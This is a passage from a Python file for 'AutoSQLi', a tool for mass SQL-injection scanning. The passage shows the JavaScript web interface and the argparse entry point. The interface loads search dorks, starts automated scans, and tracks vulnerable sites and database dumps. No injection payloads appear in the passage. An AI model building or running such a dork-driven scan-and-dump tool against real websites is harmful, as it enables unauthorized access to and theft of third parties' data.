            // Remove placeholder
            if (dumpsList.querySelector('p')) {
                dumpsList.innerHTML = '';
            }
            
            const item = document.createElement('div');
            item.style.cssText = 'background: rgba(0,255,0,0.1); border: 1px solid #00ff00; border-radius: 5px; padding: 15px; margin: 10px 0;';
            item.innerHTML = `
                <div style="color: #00ff00; font-weight: bold;">💾 ${dump.url}</div>
                <div style="color: #00cc00; margin-top: 5px;">
                    📁 Output: ${dump.output_dir}<br>
                    ⏰ ${new Date(dump.timestamp).toLocaleString()}<br>
                    ✅ Status: ${dump.status}
                </div>
            `;
            dumpsList.insertBefore(item, dumpsList.firstChild);
        }
        
        async function uploadDorks() {
            const fileInput = document.getElementById('fileInput');
            const dorksText = document.getElementById('dorksText').value;
            
            const formData = new FormData();
            
            if (fileInput.files.length > 0) {
                formData.append('file', fileInput.files[0]);
            } else if (dorksText.trim()) {
                formData.append('text', dorksText);
            } else {
                addLog('Please provide dorks via file or text', 'error');
                return;
            }
            
            try {
                const response = await fetch('/upload_dorks', {
                    method: 'POST',
                    body: formData
                });
                
                const data = await response.json();
                
                if (data.success) {
                    dorkCount = data.count;
                    document.getElementById('dorkCount').textContent = dorkCount;
                    addLog(`Loaded ${data.count} dorks successfully`, 'success');
                } else {
                    addLog(`Error: ${data.error}`, 'error');
                }
            } catch (error) {
                addLog(`Upload failed: ${error}`, 'error');
            }
        }
        
        async function startScan() {
            try {
                const response = await fetch('/start', { method: 'POST' });
                const data = await response.json();
                
                if (data.success) {
                    document.getElementById('startBtn').disabled = true;
                    document.getElementById('stopBtn').disabled = false;
                    addLog('Scan started!', 'success');
                } else {
                    addLog(`Error: ${data.error}`, 'error');
                }
            } catch (error) {
                addLog(`Failed to start scan: ${error}`, 'error');
            }
        }
        
        async function stopScan() {
            try {
                const response = await fetch('/stop', { method: 'POST' });
                const data = await response.json();
                
                if (data.success) {
                    document.getElementById('startBtn').disabled = false;
                    document.getElementById('stopBtn').disabled = true;
                    addLog('Scan stopped', 'error');
                }
            } catch (error) {
                addLog(`Failed to stop scan: ${error}`, 'error');
            }
        }
        
        async function updateStatus() {
            try {
                const response = await fetch('/status');
                const data = await response.json();
                
                const indicator = document.getElementById('statusIndicator');
                const statusText = document.getElementById('statusText');
                const currentTask = document.getElementById('currentTask');
                
                if (data.running) {
                    indicator.className = 'status-indicator status-running';
                    statusText.textContent = 'Running';
                    statusText.style.color = '#00ff00';
                    document.getElementById('startBtn').disabled = true;
                    document.getElementById('stopBtn').disabled = false;
                } else {
                    indicator.className = 'status-indicator status-idle';
                    statusText.textContent = 'Idle';
                    statusText.style.color = '#666';
                    document.getElementById('startBtn').disabled = false;
                    document.getElementById('stopBtn').disabled = true;
                }
                
                currentTask.textContent = data.task || 'None';
                
                if (data.vulnerable_count !== vulnCount) {
                    vulnCount = data.vulnerable_count;
                    document.getElementById('vulnCount').textContent = vulnCount;
                }
                
                if (data.dump_count !== dumpCount) {
                    dumpCount = data.dump_count;
                    document.getElementById('dumpCount').textContent = dumpCount;
                }
                
            } catch (error) {
                console.error('Status update failed:', error);
            }
            
            // Update every 2 seconds
            setTimeout(updateStatus, 2000);
        }
        
        // File input handler
        document.getElementById('fileInput').addEventListener('change', (e) => {
            if (e.target.files.length > 0) {
                addLog(`File selected: ${e.target.files[0].name}`, 'info');
            }
        });
        
        // Initialize
        updateStatus();
        addLog('AutoSQLi Web Interface initialized', 'success');
        addLog('Upload dorks and click "Start Automated Scan" to begin', 'info');
    </script>
</body>
</html>
"""

# ============================================================================
# MAIN FUNCTION
# ============================================================================

def main():
    """Main entry point"""
    parser = argparse.ArgumentParser(
        description='AutoSQLi - Automated SQL Injection Testing Framework',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python autosqli_web.py --web                    # Start web interface (default)
  python autosqli_web.py --web --port 8080       # Custom port
  python autosqli_web.py --web --host 0.0.0.0    # Listen on all interfaces
  
Educational cybersecurity research tool for authorized testing only.
स्वचालित SQL इंजेक्शन परीक्षण - केवल अधिकृत परीक्षण के लिए
        """
    )
    
    parser.add_argument('--web', action='store_true', default=True,
                       help='Start web interface (default)')
    parser.add_argument('--host', default='0.0.0.0',
                       help='Host to bind to (default: 0.0.0.0)')
    parser.add_argument('--port', type=int, default=5000,
                       help='Port to bind to (default: 5000)')
    parser.add_argument('--version', action='version', version=f'AutoSQLi {VERSION}')
    
    args = parser.parse_args()
    
    # Start web interface
    if args.web:
        ui = WebUI(host=args.host, port=args.port)
        ui.run()
    else:
        print(BANNER)
        print(f"{Fore.YELLOW}Use --web flag to start web interface{Style.RESET_ALL}")
        parser.print_help()

if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}[!] Interrupted by user{Style.RESET_ALL}")
        sys.exit(0)
    except Exception as e:
        print(f"\n{Fore.RED}[!] Fatal error: {e}{Style.RESET_ALL}")
        logger.exception("Fatal error")
        sys.exit(1)
